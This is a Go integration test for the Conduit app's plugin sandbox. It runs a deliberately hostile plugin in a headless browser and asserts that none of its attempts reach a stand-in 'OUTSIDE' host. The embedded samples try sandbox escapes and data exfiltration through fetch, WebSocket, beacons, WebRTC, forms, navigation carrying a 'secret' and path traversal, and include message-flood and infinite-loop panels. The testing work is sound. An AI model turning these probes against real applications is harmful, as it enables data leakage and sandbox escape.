package httpapi_test

import (
	"context"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/MartinAndreev/conduit/internal/presentation/gui/views"
)

// browserVariable names the browser for this test. It is called with the flags
// of Chromium and the address of the page, so a script can start another one.
const browserVariable = "CONDUIT_TEST_BROWSER"

const hostileManifest = `{"schema_version":2,"id":"test.notes","name":"Hostile","version":"1.0.0","execution":"sandboxed-ui",
	"contributes":{"panels":[
		{"id":"main","title":"a","location":"center","kind":"components","entry":"panel.tsx"},
		{"id":"page","title":"a","location":"center","kind":"html","entry":"page/index.html"},
		{"id":"worker","title":"a","location":"center","kind":"components","entry":"worker.tsx"},
		{"id":"html","title":"a","location":"center","kind":"html","entry":"hostile/index.html"},
		{"id":"leave","title":"a","location":"center","kind":"html","entry":"hostile/leave.html"},
		{"id":"throws","title":"a","location":"center","kind":"components","entry":"throws.tsx"},
		{"id":"broken","title":"a","location":"center","kind":"components","entry":"broken.tsx"},
		{"id":"flood","title":"a","location":"center","kind":"components","entry":"flood.tsx"},
		{"id":"loop","title":"a","location":"center","kind":"components","entry":"loop.tsx"}]}}`

var hostileFiles = map[string]string{
	"attempts.ts": `const APP = 'APP_URL', OUT = 'OUTSIDE';
export const reached: string[] = [];
export async function attempt(name: string, run: () => unknown) {
	let timer: any;
	const late = new Promise((_, reject) => { timer = setTimeout(() => reject(new Error('late')), 700); });
	try { await Promise.race([run(), late]); reached.push(name); } catch {} finally { clearTimeout(timer); }
}
const socket = (url: string) => new Promise((resolve, reject) => {
	const ws = new WebSocket(url); ws.onopen = resolve; ws.onerror = reject; ws.onclose = reject;
});
export async function network() {
	await attempt('app api', () => fetch(APP + '/api/v1/bootstrap'));
	await attempt('app api, no cors', () => fetch(APP + '/api/v1/bootstrap', { mode: 'no-cors' }));
	await attempt('network', () => fetch('http://' + OUT + '/fetch', { mode: 'no-cors' }));
	await attempt('socket', () => socket('ws://' + OUT + '/socket'));
	await attempt('app socket', () => socket(APP.replace('http', 'ws') + '/api/v1/events'));
	await attempt('module', () => import(/* @vite-ignore */ 'http://' + OUT + '/module.js'));
	await attempt('indexedDB', () => new Promise((resolve, reject) => { const r = indexedDB.open('x'); r.onsuccess = resolve; r.onerror = reject; }));
	await attempt('caches', () => caches.open('x'));
}`,
	"worker.tsx": `import { definePanel, host } from '@conduit/plugin';
import { attempt, network, reached } from './attempts';
definePanel(() => 'x');
(async () => {
	await network();
	await attempt('importScripts', () => (globalThis as any).importScripts('http://OUTSIDE/script.js'));
	await attempt('nested worker', () => new Promise((resolve, reject) => {
		const code = "fetch('http://OUTSIDE/nested',{mode:'no-cors'}).then(() => postMessage(1))";
		const w = new (globalThis as any).Worker(URL.createObjectURL(new Blob([code]))); w.onmessage = resolve; w.onerror = reject;
	}));
	await host.toast('reached: ' + reached.join(', '));
})();`,
	"hostile/index.html": `<!doctype html><link rel="stylesheet" href="http://OUTSIDE/style.css">
<style>@import 'http://OUTSIDE/import.css'; body { background: url(http://OUTSIDE/background) }</style>
<script>window.inline = true</script><img src="http://OUTSIDE/image"><iframe src="http://OUTSIDE/frame"></iframe>
<script type="module" src="./main.ts"></script><p>page</p>`,
	"hostile/main.ts": `import { connect } from '@conduit/plugin/html';
import { attempt, network, reached } from '../attempts.ts';
const conduit = await connect();
const w = window as any;
await network();
const load = (tag: string, name: string, url: string) => new Promise((resolve, reject) => {
	const element = document.createElement(tag) as any; element.onload = resolve; element.onerror = reject; element[name] = url;
	document.body.append(element);
});
await attempt('app image', () => load('img', 'src', 'APP_URL/icon-192.png'));
await attempt('app script', () => load('script', 'src', 'APP_URL/api/v1/bootstrap'));
await attempt('folder of another panel', () => fetch('APP_URL/api/v1/plugin-panels/x/a.js'));
await attempt('up from the folder', () => fetch(new URL('../..%2f..%2fbootstrap', import.meta.url), { mode: 'no-cors' }).then((r) => { if (!r.ok) throw r; }));
await attempt('parent', () => { if (!w.parent.document) throw 0; });
await attempt('local storage', () => localStorage.length);
await attempt('cookie', () => { document.cookie = 'a=1'; });
await attempt('popup', () => { if (!w.open('http://OUTSIDE/popup')) throw 0; });
await attempt('top', () => { w.top.location.href = 'http://OUTSIDE/top'; });
await attempt('inline script', () => { if (!w.inline) throw 0; });
await attempt('eval', () => (0, eval)('1'));
await attempt('form', () => new Promise((_, reject) => {
	const form = document.createElement('form'); form.action = 'http://OUTSIDE/form'; document.body.append(form); form.submit(); setTimeout(reject, 300);
}));
await attempt('beacon', () => { navigator.sendBeacon('http://OUTSIDE/beacon'); throw 0; });
await attempt('webrtc', async () => {
	const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:OUTSIDE' }] });
	peer.createDataChannel('x');
	await peer.setLocalDescription(await peer.createOffer());
	await new Promise((resolve) => setTimeout(resolve, 500));
	throw 0;
});
await attempt('webrtc in a frame', async () => {
	for (const name of ['./rtc.ts', './rtc.js']) {
		const frame = document.createElement('iframe');
		frame.srcdoc = '<script type="module" src="' + new URL(name, import.meta.url) + '"></script>';
		document.body.append(frame);
	}
	await new Promise((resolve) => setTimeout(resolve, 600));
	throw 0;
});
await attempt('preconnect', () => {
	const link = document.createElement('link'); link.rel = 'preconnect'; link.href = 'http://OUTSIDE'; document.head.append(link); throw 0;
});
await attempt('style', () => { if (getComputedStyle(document.documentElement).getPropertyValue('--background').trim() !== 'black') return; throw 0; });
if (!(await fetch(new URL('./rtc.js', import.meta.url))).ok) reached.push('not its own files');
await conduit.toast('reached: ' + reached.join(', '));
interface Unused { a: number }

setTimeout(async () => { throw new Error('page failed'); });`,
	"hostile/rtc.ts": `const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:OUTSIDE' }] });
peer.createDataChannel('x');
await peer.setLocalDescription(await peer.createOffer());`,
	"hostile/rtc.js": `const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:OUTSIDE' }] });
peer.createDataChannel('x');
peer.createOffer().then((offer) => peer.setLocalDescription(offer));`,
	"hostile/leave.html": `<!doctype html><script type="module" src="./leave.ts"></script>`,
	"hostile/leave.ts": `import { connect } from '@conduit/plugin/html';
await connect();
location.href = 'http://OUTSIDE/leave?secret';`,
	"throws.tsx": `import { definePanel } from '@conduit/plugin';

interface Row { name: string }

function App() {
	const rows: Row[] = [];
	return rows[0].name;
}
definePanel(App);`,
	"broken.tsx": "import { definePanel } from '@conduit/plugin';\ndefinePanel(() => <Stack>);\n",
	"flood.tsx": `import { definePanel } from '@conduit/plugin';
definePanel(() => 'x');
setInterval(() => { for (let i = 0; i < 5000; i++) (globalThis as any).postMessage('{"type":"log","level":"info","text":"x"}'); }, 1);`,
	"loop.tsx": `import { Button, definePanel } from '@conduit/plugin';
definePanel(() => <Button onClick={() => { while (true); }}>Loop</Button>);`,
}

// outside stands for the internet and counts everything that reaches it.
func outside(t *testing.T) (string, *atomic.Int32) {
	t.Helper()
	var reached atomic.Int32
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = listener.Close() })
	packets, err := net.ListenPacket("udp", listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = packets.Close() })
	go func() {
		buf := make([]byte, 200)
		for {
			if _, _, err := packets.ReadFrom(buf); err != nil {
				return
			}
			reached.Add(1)
			t.Log("reached the network: a UDP packet")
		}
	}()
	go func() {
		for {
			conn, err := listener.Accept()
			if err != nil {
				return
			}
			buf := make([]byte, 200)
			_ = conn.SetDeadline(time.Now().Add(time.Second))
			n, _ := conn.Read(buf)
			_ = conn.Close()
			// WebKit opens a connection for rel=preconnect, which no policy stops.
			// It carries nothing.
			if n == 0 {
				continue
			}
			reached.Add(1)
			line, _, _ := strings.Cut(string(buf[:n]), "\r\n")
			t.Logf("reached the network: %q", line)
		}
	}()
	return listener.Addr().String(), &reached
}

func TestPanelsInARealBrowser(t *testing.T) {
	browser := os.Getenv(browserVariable)
	if browser == "" {
		t.Skipf("%s does not name a browser", browserVariable)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 90*time.Second)
	defer cancel()
	out, reached := outside(t)

	var app http.Handler
	var setup []byte
	results := make(chan string, 1)
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/test/page":
			// The page has the policy of the app.
			index := httptest.NewRecorder()
			app.ServeHTTP(index, httptest.NewRequest(http.MethodGet, "/", nil))
			w.Header().Set("Content-Security-Policy", index.Header().Get("Content-Security-Policy"))
			http.ServeFile(w, r, "testdata/panel_browser.html")
		case "/test/setup":
			_, _ = w.Write(setup)
		case "/test/result":
			raw, _ := io.ReadAll(r.Body)
			results <- string(raw)
		default:
			app.ServeHTTP(w, r)
		}
	}))
	defer server.Close()

	files := map[string]string{"plugin.json": hostileManifest}
	for name, content := range hostileFiles {
		files[name] = strings.NewReplacer("APP_URL", server.URL, "OUTSIDE", out).Replace(content)
	}
	a := newPanelAPI(t, files)
	app = views.Handler("en", views.WithServeGuard(server.Listener.Addr().String()), views.WithBootstrapFunc(func() views.BootstrapConfig {
		return views.BootstrapConfig{HTTPURL: a.url, AuthToken: a.token}
	}))
	urls := map[string]string{}
	for key, panel := range map[string]string{"components": "main", "page": "page", "worker": "worker", "html": "html", "leave": "leave",
		"throws": "throws", "broken": "broken", "flood": "flood", "loop": "loop"} {
		urls[key] = a.open(map[string]any{"panel_id": panel}).URL
	}
	setup, _ = json.Marshal(map[string]any{"panels": urls})

	profile := t.TempDir()
	cmd := exec.CommandContext(ctx, browser, "--headless", "--no-first-run", "--disable-gpu", "--use-mock-keychain",
		"--remote-debugging-port=0", "--user-data-dir="+profile, server.URL+"/test/page")
	cmd.Env = append(os.Environ(), "HOME="+profile)
	var log strings.Builder
	cmd.Stderr = &log
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() {
		_ = cmd.Process.Kill()
		_ = cmd.Wait()
	}()

	var raw string
	select {
	case raw = <-results:
	case <-ctx.Done():
		_ = cmd.Process.Kill()
		_ = cmd.Wait()
		t.Fatalf("no answer from the browser: %s", log.String())
	}
	type report struct{ Message, Stack string }
	var got struct {
		Components struct {
			Rows   []map[string]any
			Set    map[string]any
			Errors []report
		}
		Page struct {
			Ready  bool
			Errors []report
		}
		Worker string
		HTML   struct {
			Text  string
			Error report
		}
		Throws, Broken report
		Flood          struct {
			Stopped      bool
			Count, After int
		}
		Loop struct {
			Stopped          bool
			Seconds, Longest float64
		}
	}
	if err := json.Unmarshal([]byte(raw), &got); err != nil {
		t.Fatalf("%v: %s", err, raw)
	}
	t.Log(raw)
	saved, _ := json.Marshal(got.Components.Set)
	if len(got.Components.Rows) != 1 || !strings.Contains(string(saved), `"title":"two"`) || len(got.Components.Errors) != 0 {
		t.Errorf("components: %+v", got.Components)
	}
	if !got.Page.Ready || len(got.Page.Errors) != 0 {
		t.Errorf("page: %+v", got.Page)
	}
	if got.Worker != "reached: " {
		t.Errorf("worker %q", got.Worker)
	}
	if got.HTML.Text != "reached: " {
		t.Errorf("html %q", got.HTML.Text)
	}
	if want := "page failed (hostile/main.ts:49:"; !strings.HasPrefix(got.HTML.Error.Message, want) {
		t.Errorf("html error %+v, want %s", got.HTML.Error, want)
	}
	if !strings.Contains(got.Throws.Message, "(throws.tsx:7:") {
		t.Errorf("throws: %+v", got.Throws)
	}
	if !strings.Contains(got.Broken.Message, "broken.tsx:3:1:") {
		t.Errorf("broken: %+v", got.Broken)
	}
	if !got.Flood.Stopped || got.Flood.After != 0 {
		t.Errorf("flood: %+v", got.Flood)
	}
	if !got.Loop.Stopped || got.Loop.Seconds < 4 || got.Loop.Seconds > 8 || got.Loop.Longest > 1000 {
		t.Errorf("loop: %+v", got.Loop)
	}
	if n := reached.Load(); n != 0 {
		t.Errorf("%d connections left the panels", n)
	}
}
